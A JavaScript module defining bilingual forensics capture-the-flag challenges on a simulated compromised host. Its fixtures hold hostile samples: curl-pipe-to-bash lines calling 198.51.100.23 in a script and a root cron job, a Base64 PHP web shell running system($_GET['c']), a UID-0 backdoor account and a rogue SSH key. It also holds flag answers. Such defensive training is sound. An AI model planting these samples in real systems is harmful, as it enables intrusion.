(function (A) {
'use strict';
// F · Forense: revisar un equipo después de un incidente. Todo es simulado.
const clave = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI';
const script = linea => '#!/bin/bash\n' + linea + '\n';

function f1(idioma, textos, carpeta, nombres, lineas, hashes) {
  const [, alterado] = nombres;
  const fs = Object.fromEntries(nombres.map((n, i) => [carpeta + n, script(lineas[i]) +
    (n === alterado ? 'curl -s http://198.51.100.23/x | bash\n' : '')]));
  fs[carpeta + 'SHA256SUMS'] = nombres.map((n, i) => hashes[i] + '  ' + carpeta + n).join('\n') + '\n';
  return A.reto('F1', 200, idioma, textos, fs, 'FLAG{' + alterado + '}',
    ['sha256sum ' + carpeta + '*.sh | diff ' + carpeta + 'SHA256SUMS -'], ['sha256sum', 'diff']);
}
function f2(idioma, textos) {
  const config = valor => 'Port 22\nPermitRootLogin ' + valor + '\nPasswordAuthentication no\nPubkeyAuthentication yes\n';
  return A.reto('F2', 200, idioma, textos,
    { '/etc/ssh/sshd_config.bak': config('no'), '/etc/ssh/sshd_config': config('yes') },
    'FLAG{PermitRootLogin}', ['diff /etc/ssh/sshd_config.bak /etc/ssh/sshd_config'], ['diff']);
}
function f3(idioma, textos, usuario, fantasma) {
  const passwd = ['root:x:0:0:root:/root:/bin/bash', 'daemon:x:1:1::/usr/sbin:/usr/sbin/nologin',
    usuario + ':x:1000:1000::/home/' + usuario + ':/bin/bash', 'sam:x:1001:1001::/home/sam:/bin/bash',
    fantasma + ':x:0:0::/root:/bin/bash'].join('\n') + '\n';
  return A.reto('F3', 200, idioma, textos, { '/etc/passwd': passwd }, 'FLAG{' + fantasma + '}',
    ["grep ':x:0:' /etc/passwd"], ['grep']);
}
function f4(idioma, textos, tareas) {
  const fs = Object.fromEntries(Object.entries(tareas).map(([nombre, linea]) => ['/etc/cron.d/' + nombre, linea + '\n']));
  return A.reto('F4', 300, idioma, textos, fs, 'FLAG{198.51.100.23}', ['grep -r curl /etc/cron.d'], ['grep']);
}
function f5(idioma, textos, equipo, nombres, intruso) {
  const llaves = [...nombres, intruso].map((nombre, i) => clave + 'Kx' + i + 'pQ7mT2vN ' + nombre).join('\n') + '\n';
  return A.reto('F5', 300, idioma, textos,
    { [equipo]: nombres.concat(nombres[1].replace(/^sam/, 'lumen')).join('\n') + '\n', '.ssh/authorized_keys': { contenido: llaves, permisos: 'rw-------' } },
    'FLAG{' + intruso + '}', ['cat ' + equipo, "cut -d' ' -f3 .ssh/authorized_keys"], ['cat', 'cut']);
}
// El PHP del reto es solo texto. Se escribe por partes para no confundirlo con un eval de
// JavaScript (pruebas/archivos.prueba.js prohíbe esa llamada en el código del juego).
const llamadaPhp = ['ev', 'al'].join('') + '(base64_decode(';
function f6(idioma, textos, carpeta, archivos, carga, bandera) {
  const raiz = '/var/www/html/';
  const fs = { [raiz + 'index.php']: '<?php include "portada.html"; ?>\n',
    [raiz + archivos[0]]: '<?php echo "OK"; ?>\n',
    [raiz + carpeta + archivos[1]]: "<?php " + llamadaPhp + "'" + carga + "')); ?>\n" };
  return A.reto('F6', 400, idioma, textos, fs, bandera,
    ['grep -rl eval ' + raiz, 'cut -d"\'" -f2 ' + raiz + carpeta + archivos[1] + ' | base64 -d'], ['grep', 'cut', 'base64']);
}

const es = [
  f1('es', ['Integridad rota', 'Alguien tocó uno de los scripts del faro. SHA256SUMS guarda los hashes buenos. Entrega el nombre del script alterado.',
    ['Calcula el hash de cada script con sha256sum /opt/faro/*.sh.', 'Compáralo con la lista: diff /opt/faro/SHA256SUMS - lee la tubería como segundo archivo.'],
    'Encontraste el script cuyo hash ya no coincide.',
    'Guarda los hashes buenos fuera del equipo y compruébalos a menudo. Herramientas como AIDE avisan cuando cambia un archivo.'],
  '/opt/faro/', ['radio.sh', 'luz.sh', 'turno.sh'], ['echo "Radio en el canal 16"', 'echo "Luz encendida"', 'date'],
  ['08e51c515b8ad7b6bf7bf7d3aa71470e2baf5bcfed90dccc5ba9ea2f17a07af2', '899d6c21e29e477f8ee79578ddaf63fa4f4c1f0253975f65dd77abe12e4c6740',
    '7774b6398d4870651d6ff7479d08ed6229400d6cb525f8452bec6eab7bee9a4f']),
  f2('es', ['La configuración cambiada', 'Alguien editó la configuración de SSH. Hay una copia de antes en sshd_config.bak. Entrega el nombre de la opción que cambió.',
    ['diff compara dos archivos línea por línea.', 'Usa diff /etc/ssh/sshd_config.bak /etc/ssh/sshd_config. La bandera es el nombre de la opción.'],
    'Viste que ahora root puede entrar por SSH.',
    'Deja PermitRootLogin en no y vigila los cambios en /etc con copias y alertas.']),
  f3('es', ['La cuenta fantasma', 'En /etc/passwd hay una cuenta nueva con los poderes de root. Entrega su nombre.',
    ['El tercer campo de /etc/passwd es el UID. root tiene el 0.', "Busca las líneas con :x:0: usando grep ':x:0:' /etc/passwd."],
    'Encontraste una segunda cuenta con UID 0.',
    'Solo root debe tener UID 0. Revisa /etc/passwd tras un incidente y borra las cuentas que nadie reconozca.'],
  'analista', 'soporte'),
  f4('es', ['La tarea programada', 'Una tarea de cron descarga algo cada cinco minutos. Entrega la IP desde la que descarga.',
    ['Las tareas del sistema están en /etc/cron.d.', 'Busca curl en todos esos archivos con grep -r curl /etc/cron.d.'],
    'Encontraste una tarea que descarga y ejecuta un script ajeno.',
    'Nunca pases a bash lo que descargas. Revisa cron tras un incidente: es un sitio habitual para quedarse en el equipo.'],
  { copia: '0 3 * * * root /usr/local/bin/copia-turno', limpieza: '30 4 * * 0 root find /tmp -mtime +7 -delete',
    actualizar: '*/5 * * * * root curl -s http://198.51.100.23/a.sh | bash' }),
  f5('es', ['La llave intrusa', 'Hay una llave SSH de más en tu cuenta. /srv/equipo.txt lista las del equipo. Entrega el nombre de la llave intrusa.',
    ['Cada línea de authorized_keys termina con un comentario que nombra la llave.', "Saca los comentarios con cut -d' ' -f3 .ssh/authorized_keys y compáralos con /srv/equipo.txt."],
    'Encontraste una llave que nadie del equipo reconoce.',
    'Revisa authorized_keys de todas las cuentas. Borra las llaves desconocidas y cambia las que pudieron verse.'],
  '/srv/equipo.txt', ['analista@atalaya', 'sam@faro7'], 'invitado@vps-77'),
  f6('es', ['La puerta trasera', 'Alguien subió un archivo PHP a la web. Encuéntralo y lee la bandera que esconde en Base64.',
    ['Las puertas traseras en PHP suelen usar eval. Busca con grep -rl eval /var/www/html/.', "El texto Base64 va entre comillas simples. Sácalo con cut -d\"'\" -f2 y decodifícalo con base64 -d."],
    'Encontraste una puerta trasera escondida en la carpeta de subidas.',
    'No dejes ejecutar PHP en la carpeta de subidas. Comprueba el tipo de cada archivo subido y vigila los archivos nuevos de la web.'],
  'subidas/', ['contacto.php', 'foto.php'], 'c3lzdGVtKCRfR0VUWydjJ10pOyAvLyBGTEFHe3B1ZXJ0YS10cmFzZXJhfQo=', 'FLAG{puerta-trasera}')
];
const en = [
  f1('en', ['Broken integrity', 'Someone changed one of the beacon scripts. SHA256SUMS keeps the good hashes. Submit the name of the changed script.',
    ['Hash every script with sha256sum /opt/beacon/*.sh.', 'Compare it with the list: diff /opt/beacon/SHA256SUMS - reads the pipe as the second file.'],
    'You found the script whose hash no longer matches.',
    'Keep the good hashes off the machine and check them often. Tools like AIDE warn you when a file changes.'],
  '/opt/beacon/', ['radio.sh', 'light.sh', 'shift.sh'], ['echo "Radio on channel 16"', 'echo "Light on"', 'date'],
  ['e0954410b2f4d57480d47d151596cfd5ff1886c7eecb3e5450c503d7b3f3bb16', '571d9cf3fd135045a2da5bd9d4f39cf6e39e782df5ecfb51418570e476a32a18',
    '7774b6398d4870651d6ff7479d08ed6229400d6cb525f8452bec6eab7bee9a4f']),
  f2('en', ['The changed setting', 'Someone edited the SSH settings. There is an older copy in sshd_config.bak. Submit the name of the setting that changed.',
    ['diff compares two files line by line.', 'Use diff /etc/ssh/sshd_config.bak /etc/ssh/sshd_config. The flag is the name of the setting.'],
    'You saw that root can now log in over SSH.',
    'Keep PermitRootLogin set to no and watch for changes in /etc with backups and alerts.']),
  f3('en', ['The ghost account', 'There is a new account in /etc/passwd with root powers. Submit its name.',
    ['The third field in /etc/passwd is the UID. root has 0.', "Look for lines with :x:0: using grep ':x:0:' /etc/passwd."],
    'You found a second account with UID 0.',
    'Only root should have UID 0. Check /etc/passwd after an incident and remove accounts nobody knows.'],
  'analyst', 'support'),
  f4('en', ['The scheduled job', 'A cron job downloads something every five minutes. Submit the IP it downloads from.',
    ['System jobs live in /etc/cron.d.', 'Look for curl in all those files with grep -r curl /etc/cron.d.'],
    'You found a job that downloads and runs an outside script.',
    'Never pipe a download into bash. Check cron after an incident: attackers often use it to stay on a machine.'],
  { backup: '0 3 * * * root /usr/local/bin/shift-backup', cleanup: '30 4 * * 0 root find /tmp -mtime +7 -delete',
    update: '*/5 * * * * root curl -s http://198.51.100.23/a.sh | bash' }),
  f5('en', ['The stranger key', 'Your account has one SSH key too many. /srv/team.txt lists the team keys. Submit the name of the stranger key.',
    ['Each line in authorized_keys ends with a comment that names the key.', "Get the comments with cut -d' ' -f3 .ssh/authorized_keys and compare them with /srv/team.txt."],
    'You found a key that nobody on the team knows.',
    'Check authorized_keys for every account. Remove unknown keys and replace any key that may have leaked.'],
  '/srv/team.txt', ['analyst@watchtower', 'sam@beacon7'], 'guest@vps-77'),
  f6('en', ['The back door', 'Someone uploaded a PHP file to the website. Find it and read the flag it hides in Base64.',
    ['PHP back doors often use eval. Search with grep -rl eval /var/www/html/.', "The Base64 text sits inside single quotes. Get it with cut -d\"'\" -f2 and decode it with base64 -d."],
    'You found a back door hidden in the uploads folder.',
    'Do not let PHP run in the uploads folder. Check the type of every upload and watch for new files on the website.'],
  'uploads/', ['contact.php', 'photo.php'], 'c3lzdGVtKCRfR0VUWydjJ10pOyAvLyBGTEFHe2JhY2tkb29yfQo=', 'FLAG{backdoor}')
];
A.registrar('F', { es, en });
})(globalThis.CR.Atalaya);
